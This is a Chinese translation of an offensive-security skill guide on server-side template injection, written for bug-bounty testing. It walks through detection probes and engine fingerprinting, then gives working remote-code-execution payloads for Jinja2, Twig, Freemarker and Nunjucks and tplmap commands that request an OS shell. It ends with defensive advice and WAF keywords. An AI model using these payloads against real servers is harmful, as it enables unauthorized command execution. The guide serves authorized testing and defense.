---
name: server-side-template-injection
title: 服务端模板注入（SSTI）
description: 识别并利用 Web 应用中的服务端模板注入（SSTI）漏洞。在测试使用 Jinja2（Python）、Twig（PHP）、Freemarker（Java）或 Pug（Node.js）等模板引擎渲染动态内容的 Web 应用时使用本技能。涵盖通过数学求值进行识别、上下文映射、逃逸沙箱以及实现远程代码执行（RCE）。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [ssti, template-injection, web-vulnerabilities, rce, jinja2, twig, freemarker, bug-bounty]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/server-side-template-injection/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# 服务端模板注入（SSTI）

## 使用场景
- 当发现输入字段（例如用户名、邮件模板、URL 参数）被直接渲染或反射到对应网页上且未做净化处理时。
- 当 XSS（跨站脚本）Payload 被拦截或转义，但服务器似乎在解释特殊括号字符（`{{ }}`、`${ }`、`<% %>`）时。
- 当试图将简单的输入反射缺陷升级为服务器上的完整远程代码执行（RCE）时。


## 前置条件
- 漏洞赏金项目提供的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：检测与识别

```text
# 概念：如果应用不安全地将用户输入传入模板渲染引擎，
# 它就会对包裹在模板语法中的数学表达式进行求值。

# 1. 用标准模板标签探测应用
{{7*7}}
${7*7}
<%= 7*7 %>
${{7*7}}
#{7*7}
*{7*7}

# 2. 分析响应
# 如果应用原样反射："{{7*7}}" -> 不存在漏洞，或标签不对。
# 如果应用反射："49" -> 严重！存在 SSTI。服务器对数学表达式求值了。
# 如果应用抛出错误：堆栈跟踪通常会揭示确切的引擎（例如 "Jinja2 Exception"、"Twig Error"）。
```

### 阶段 2：引擎映射

```text
# 一旦证实存在数学求值，你必须确定运行的是哪一种模板引擎，
# 因为具体 Payload 在 Python、Java、Ruby 与 PHP 引擎之间差异极大。

# PortSwigger SSTI 决策树：
# 输入：{{7*'7'}}
# - 如果输出为 49     -> 看起来像 Twig（PHP）
# - 如果输出为 7777777 -> 看起来像 Jinja2（Python）或 Nunjucks（Node）
# - 如果输出为错误   -> 尝试 Java/Ruby 语法。

# 输入：${7/0}
# Java 引擎（Freemarker、Velocity）会抛出特定的算术异常。
```

### 阶段 3：上下文逃逸与沙箱规避

```text
# 大多数模板引擎运行在"沙箱"中，阻止直接访问底层操作系统。
# 目标是遍历对象图，找到允许系统执行的类（例如 `os.popen`）。

# --- 利用 JINJA2（PYTHON / FLASK） --- #

# 1. 基类遍历
# 获取对象类，向上遍历到基对象（`object`），然后找到内存中加载的所有子类。
{{ ''.__class__.__mro__[1].__subclasses__() }}

# 输出将是包含数百个 Python 类的大型数组。
# 在输出中搜索能够执行命令的类，例如 `subprocess.Popen`、`os._wrap_close` 或 `importlib`。

# 2. 提取索引（例如我们发现 `<class 'os._wrap_close'>` 位于索引 117）
{{ ''.__class__.__mro__[1].__subclasses__()[117] }}

# 3. Payload 构造（实现 RCE）
# 将 shell 命令传给映射到的执行类。
{{ ''.__class__.__mro__[1].__subclasses__()[117].__init__.__globals__['popen']('id').read() }}
# 输出：uid=1000(www-data) gid=1000(www-data)
```

### 阶段 4：利用其它常见引擎

```text
# --- 利用 TWIG（PHP） --- #
# 利用 `registerUndefinedFilterCallback` 执行任意 PHP 函数。
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{app.request.server.all|keys|join(',')}}

# --- 利用 FREEMARKER（JAVA） --- #
# 暴露 `freemarker.template.utility.Execute` 类。
<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("id") }

# --- 利用 NUNJUCKS（NODE.JS） --- #
# 沿原型链向上攀爬，触达原生 Node.js 进程。
{{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}
```

### 阶段 5：通过 Tplmap 自动化测试

```bash
# Tplmap 在概念上模仿 SQLmap，但专为模板注入设计。

# 1. 克隆 Tplmap
git clone https://github.com/epinna/tplmap.git

# 2. 扫描特定参数
python2 tplmap.py -u "http://target.com/page?name=inject_here"

# 3. 请求反弹 Shell（如果引擎存在漏洞且支持 RCE）
python2 tplmap.py -u "http://target.com/page?name=inject_here" --os-shell
```


## 🔵 蓝队检测与防御
- **无逻辑模板**：最安全的防御是迁移到"无逻辑"模板引擎（例如不带 helper 函数的 Mustache/Handlebars），它们明确无法执行代码，即使未净化的用户输入被求值也不会执行。
- **严格分离**：绝不要使用包含用户输入的字符串拼接来动态构造模板文件。用户输入应始终作为数据参数传入，*上下文化*地置于静态、预定义的模板中。
  - 有漏洞：`template = Template("Hello " + user_input)`
  - 安全：`template = Template("Hello {{ name }}"); template.render(name=user_input)`
- **沙箱隔离**：现代模板环境应具备严格的安全配置，锁定其读取文件系统或派生子进程的能力。
- **WAF 规则**：对多个括号序列 `{{`、`${`、`<%` 与常见反射关键字（`__class__`、`subclasses`、`require`、`exec`）的组合进行告警。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| SSTI | 当用户输入被错误地直接嵌入模板时发生，允许执行逻辑 |
| Template Engine | 设计用于将基础 HTML/数据模板与特定数据模型组合的软件（Jinja2、Twig） |
| MRO | Method Resolution Order（方法解析顺序）；在 Python 中是一个类元组，表示 Python 查找方法的顺序。在 SSTI 中用于向上遍历执行链 |
| RCE | Remote Code Execution（远程代码执行）；最终目标，允许攻击者运行任意操作系统命令 |

## 输出格式
```
SSTI 漏洞报告
=========================
端点：POST /api/v1/generate_report
参数：`custom_title`
模板引擎：Jinja2（Python）

摘要：
报告生成页面上的 `custom_title` 参数存在服务端模板注入漏洞。底层 Flask Web 框架使用原始用户输入动态构造 Jinja2 模板字符串。

证据：
提交 Payload `{{7*7}}` 后，PDF 输出页眉渲染为 "49"。
提交 Payload：
`{{ ''.__class__.__mro__[1].__subclasses__()[117].__init__.__globals__['popen']('whoami').read() }}`

页面上渲染的执行输出：
`svc_reporting_app`

影响：高危/严重。这允许未认证的远程代码执行（RCE）以及对 Web 服务器容器的完整 shell 访问。
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- PortSwigger：[Server-side template injection](https://portswigger.net/web-security/ssti)
- HackTricks：[SSTI Payloads & Syntax](https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection)
- Tplmap：[GitHub Repository](https://github.com/epinna/tplmap)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/server-side-template-injection/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
